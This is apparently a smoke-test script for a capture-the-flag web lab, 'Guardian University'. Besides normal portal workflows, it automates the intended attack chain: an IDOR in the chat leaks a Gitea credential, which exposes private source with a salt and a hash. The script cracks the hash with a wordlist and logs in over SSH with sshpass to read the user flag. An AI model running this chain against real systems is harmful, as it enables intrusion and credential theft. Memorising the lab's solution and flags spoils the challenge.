#!/usr/bin/env python3
import base64
import json
import json
import os
import re
import html
from urllib.parse import parse_qs, urlsplit
import subprocess
import tempfile
import time
from pathlib import Path

MANIFEST = json.loads(Path("/tests/manifest.json").read_text())
FLAGS = MANIFEST["flags"]

import requests
from openpyxl import Workbook

DOMAIN = os.environ.get("GUARDIAN_DOMAIN", "trytopwn.test").strip().lower()
if DOMAIN != "trytopwn.test":
    raise RuntimeError("Smoke tests require GUARDIAN_DOMAIN=trytopwn.test")
PORTAL = "http://portal.guardian." + DOMAIN
LANDING = "http://guardian." + DOMAIN
GITEA = "http://gitea.guardian." + DOMAIN
PORTAL_REPO = "portal.guardian." + DOMAIN
FLAGS = json.loads(Path("/tests/manifest.json").read_text())["flags"]


def check(condition, label):
    if not condition:
        raise SystemExit("FAIL: " + label)
    print("PASS: " + label, flush=True)


def login(username, password):
    session = requests.Session()
    response = session.post(
        PORTAL + "/login.php",
        data={"username": username, "password": password},
        allow_redirects=True,
        timeout=20,
    )
    check(response.status_code == 200, username + " login")
    return session


def form_token(page):
    match = re.search(r'name="csrf_token"\s+value="([^"]+)"', page)
    if not match:
        raise RuntimeError("form CSRF token was not rendered")
    return match.group(1)


def discover_staff_chat_ids(student):
    directory = student.get(PORTAL + "/student/chat.php", timeout=15)
    check(directory.status_code == 200 and "Directory" in directory.text,
          "student contact directory")
    contacts = {}
    pattern = re.compile(
        r'<li>\\s*<span>\\s*<strong>(.*?)</strong>\\s*'
        r'<small>(.*?)</small>\\s*</span>\\s*<a href="([^"]+)"',
        re.IGNORECASE | re.DOTALL,
    )
    for full_name, identity, href in pattern.findall(directory.text):
        values = parse_qs(urlsplit(html.unescape(href)).query)
        own_ids = values.get("chat_users[0]", [])
        contact_ids = values.get("chat_users[1]", [])
        if len(own_ids) != 1 or len(contact_ids) != 1:
            continue
        username = identity.split("·", 1)[0].strip().lower()
        if full_name.strip().lower() == "guardian administrator" or username == "admin":
            contacts["admin"] = contact_ids[0]
        if full_name.strip().lower() == "jamil enockson" or username == "jamil.enockson":
            contacts["jamil"] = contact_ids[0]
    admin_id, jamil_id = contacts.get("admin"), contacts.get("jamil")
    check(bool(admin_id and jamil_id and admin_id != jamil_id),
          "visible directory identifies the two staff contacts")
    return admin_id, jamil_id


def main():
    landing = requests.get(LANDING + "/", timeout=15)
    check(landing.status_code == 200 and "GUARDIAN UNIVERSITY" in landing.text, "public landing")

    student = login("GU0142023", "GU1234")
    home = student.get(PORTAL + "/student/home.php", timeout=15)
    check("My Courses" in home.text, "student dashboard")
    assignments = student.get(PORTAL + "/student/assignments.php", timeout=15)
    check("Web Application Security Review" in assignments.text, "assignment listing")
    profile = student.get(PORTAL + "/student/profile.php", timeout=15)
    check("GU0142023" in profile.text, "student profile")
    admin_id, jamil_id = discover_staff_chat_ids(student)
    chat = student.get(
        PORTAL + "/student/chat.php",
        params={"chat_users[0]": admin_id, "chat_users[1]": jamil_id},
        timeout=15,
    )
    check(FLAGS["chat_idor"] in chat.text, "student chat and seeded IDOR record")
    check(FLAGS["lecturer_session"] not in chat.text, "student cannot see lecturer-only content")
    denied_lecturer = student.get(PORTAL + "/lecturer/index.php", allow_redirects=False, timeout=15)
    check(denied_lecturer.status_code == 403, "student role cannot access lecturer workspace")
    denied_admin = student.get(PORTAL + "/admin/index.php", allow_redirects=False, timeout=15)
    check(denied_admin.status_code == 403, "student role cannot access administration")

    private_repo = requests.get(
        GITEA + "/api/v1/repos/Guardian/" + PORTAL_REPO + "/contents/config/config.php",
        auth=("jamil.enockson", "DHsNnk3V503"),
        timeout=15,
    )
    check(private_repo.status_code == 200, "IDOR-disclosed Gitea credential opens private portal source")
    source = base64.b64decode(private_repo.json()["content"]).decode("utf-8")
    check("'db_password'" in source and "'salt'" in source, "Gitea source contains the database connection settings")
    seed_response = requests.get(
        GITEA + "/api/v1/repos/Guardian/" + PORTAL_REPO + "/contents/scripts/seed.php",
        auth=("jamil.enockson", "DHsNnk3V503"),
        timeout=15,
    )
    check(seed_response.status_code == 200, "private Gitea seed source is readable")
    seed_source = base64.b64decode(seed_response.json()["content"]).decode("utf-8")
    salt_match = re.search(r"'salt'\s*=>\s*'([^']+)'", source)
    hash_match = re.search(r"\?\s*'([a-f0-9]{64})'", seed_source)
    check(salt_match is not None and hash_match is not None, "Gitea source exposes the salt and account hash")
    import hashlib
    recovered = next(
        (word for word in Path("/tests/wordlist-mini.txt").read_text().splitlines()
         if hashlib.sha256((word + salt_match.group(1)).encode()).hexdigest() == hash_match.group(1)),
        None,
    )
    check(recovered is not None, "offline dictionary recovers the SSH account credential")
    ssh = subprocess.run(
        [
            "sshpass", "-p", recovered, "ssh", "-p", "22",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=10",
            "jamil@guardian." + DOMAIN,
            "id -un && cat /home/jamil/user.txt",
        ],
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    ssh_lines = ssh.stdout.splitlines()
    check(ssh.returncode == 0 and len(ssh_lines) == 2 and ssh_lines[0] == "jamil", "recovered credential grants a real SSH login as jamil")
    check(ssh_lines[1] == FLAGS["jamil"], "player retrieves the exact Jamil User Flag over SSH")
    anonymous_repo = requests.get(
        GITEA + "/api/v1/repos/Guardian/" + PORTAL_REPO,
        timeout=15,
    )
    check(anonymous_repo.status_code in (403, 404), "private Gitea repository is not anonymously readable")

    with tempfile.TemporaryDirectory(prefix="guardian-smoke-") as directory:
        workbook_path = Path(directory) / "guardian-ci-workbook.xlsx"
        workbook = Workbook()
        workbook.active["A1"] = "Guardian CI workbook preview marker"
        workbook.create_sheet("Course Summary")["A1"] = "Second worksheet"
        workbook.save(workbook_path)

        submission_page = student.get(PORTAL + "/student/submission.php", params={"id": "1"}, timeout=15)
        upload_token = form_token(submission_page.text)
        with workbook_path.open("rb") as workbook_file:
            upload = student.post(
                PORTAL + "/student/submission.php",
                params={"id": "1"},
                data={"csrf_token": upload_token},
                files={
                    "attachment": (
                        "guardian-ci-workbook.xlsx",
                        workbook_file,
                        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                    )
                },
                allow_redirects=True,
                timeout=25,
            )
        check(upload.status_code == 200 and "waiting for lecturer review" in upload.text, "real XLSX assignment upload")

        lecturer = login("sammy.treat", "SammyLecturer2026!")
        lecturer_home = lecturer.get(PORTAL + "/lecturer/index.php", timeout=15)
        check("Lecturer Workspace" in lecturer_home.text, "lecturer dashboard normal access")
        submissions = lecturer.get(PORTAL + "/lecturer/submissions.php", timeout=15)
        check("guardian-ci-workbook.xlsx" in submissions.text, "lecturer submission queue")
        submission_match = re.search(
            r'data-submission-id="([0-9]+)"[^>]+href="/lecturer/view-submission\.php\?id=\1"',
            submissions.text,
        )
        check(submission_match is not None, "lecturer can open the uploaded workbook")
        preview = lecturer.get(
            PORTAL + "/lecturer/view-submission.php",
            params={"id": submission_match.group(1)},
            timeout=30,
        )
        check(
            preview.status_code == 200 and "Guardian CI workbook preview marker" in preview.text,
            "real PhpSpreadsheet HTML preview HTTP " + str(preview.status_code) + ": " + preview.text[:500],
        )
        denied_admin = lecturer.get(PORTAL + "/admin/index.php", allow_redirects=False, timeout=15)
        check(denied_admin.status_code in (302, 403), "lecturer role cannot access administration")

        notice_page = lecturer.get(PORTAL + "/lecturer/notices/create.php", timeout=15)
        notice_token = form_token(notice_page.text)
        notice_title = "Guardian CI browser review " + str(time.time_ns())
        notice = lecturer.post(
            PORTAL + "/lecturer/notices/create.php",
            data={
                "title": notice_title,
                "content": "Routine notice used to verify the university review workflow.",
                "reference_link": GITEA + "/Guardian/guardian." + DOMAIN + "/raw/branch/main/index.html",
                "csrf_token": notice_token,
            },
            allow_redirects=True,
            timeout=20,
        )
        check(notice.status_code == 200, "lecturer creates a notice for review")

        admin = login("admin", "Admin2026!")
        create_page = admin.get(PORTAL + "/admin/createuser.php", timeout=15)
        create_username = "guardian-ci-" + str(time.time_ns())
        create_password = "GuardianCI-" + str(time.time_ns()) + "!"
        create_response = admin.post(
            PORTAL + "/admin/createuser.php",
            data={
                "csrf_token": form_token(create_page.text),
                "username": create_username,
                "password": create_password,
                "full_name": "Guardian CI Test Account",
                "email": create_username + "@guardian." + DOMAIN,
                "user_role": "student",
            },
            allow_redirects=True,
            timeout=20,
        )
        check(create_response.status_code == 200, "administrator creates a new account through the normal form")
        created_account = login(create_username, create_password)
        created_home = created_account.get(PORTAL + "/student/home.php", timeout=15)
        check("My Courses" in created_home.text, "newly created account authenticates with its generated user ID")
        dashboard = admin.get(PORTAL + "/admin/index.php", timeout=15)
        check("Administration" in dashboard.text, "administrator dashboard")
        report = admin.get(PORTAL + "/admin/reports.php", timeout=15)
        check("University System Status" in report.text, "administrator report normal access")

        approved = False
        for _ in range(45):
            approved_page = admin.get(PORTAL + "/admin/notices.php", params={"status": "approved"}, timeout=15)
            if notice_title in approved_page.text and "Status: approved" in approved_page.text:
                approved = True
                break
            time.sleep(2)
        check(approved, "real Chromium reviewer visits and approves a normal notice")

    gitea = requests.get(GITEA + "/user/login", timeout=15)
    check(gitea.status_code == 200, "Gitea login page")
    print("Guardian normal-business and browser-review smoke passed", flush=True)


if __name__ == "__main__":
    main()
